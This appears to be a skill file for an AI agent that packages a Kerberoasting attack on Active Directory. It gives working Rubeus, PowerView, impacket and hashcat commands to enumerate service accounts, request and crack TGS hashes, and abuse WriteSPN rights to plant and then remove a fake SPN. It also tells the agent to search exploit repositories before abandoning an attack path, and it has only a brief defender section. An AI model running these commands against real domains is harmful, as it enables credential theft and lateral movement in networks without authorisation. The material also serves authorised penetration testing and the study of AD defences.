---
name: offensive-kerberoasting
description: "Kerberoasting methodology for Active Directory: enumerate SPN-bearing user accounts, request service tickets (TGS), crack RC4/AES offline, targeted WriteSPN abuse, and AES-only roasting. Use when you have domain user creds and want service-account passwords. Tools: Rubeus, GetUserSPNs, hashcat 13100/19700. Trigger: Kerberoast, SPN roast, TGS cracking, serviceprincipalname."
---

# Kerberoasting

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

Request TGS for accounts with SPNs set, crack offline. Prefer user accounts (machine accounts usually long random passwords).

## Quick Workflow

1. Enumerate users with SPNs (LDAP / Rubeus / GetUserSPNs)
2. Request TGS (`/nowrap` for clean hashes)
3. Crack RC4 (`13100`) then AES (`19700`) if needed
4. If you have `WriteSPN`/`GenericWrite` on a user: set fake SPN → roast → clear SPN
5. Reuse cracked password for lateral / ADCS / relay

---

## Enumeration & roast

```powershell
Get-DomainUser -SPN | Select samaccountname,serviceprincipalname
Rubeus.exe kerberoast /outfile:tgs.txt /nowrap
Rubeus.exe kerberoast /aes /outfile:tgs_aes.txt
```

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.1 -request
hashcat -m 13100 tgs.txt rockyou.txt -r OneRuleToRuleThemAll.rule
# AES TGS
hashcat -m 19700 tgs_aes.txt rockyou.txt
```

---

## Targeted Kerberoast (WriteSPN)

```powershell
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/SPN'}
Rubeus.exe kerberoast /user:victim
Set-DomainObject -Identity victim -Clear serviceprincipalname
```

---

## Detection / Defender View

- Monitor unusual TGS requests for many SPNs from one host
- Prefer AES-only + long gMSA passwords; alert on SPN changes

---

## Engagement Cheatsheet

```text
1) GetUserSPNs -request → hashcat 13100
2) AES roast if RC4 empty
3) WriteSPN targeted roast if ACL allows
```

## Key References

- HackTricks: `windows-hardening/active-directory-methodology/`
- Related: `offensive-active-directory` (index), sibling AD skills
- HT: `kerberoast.md`
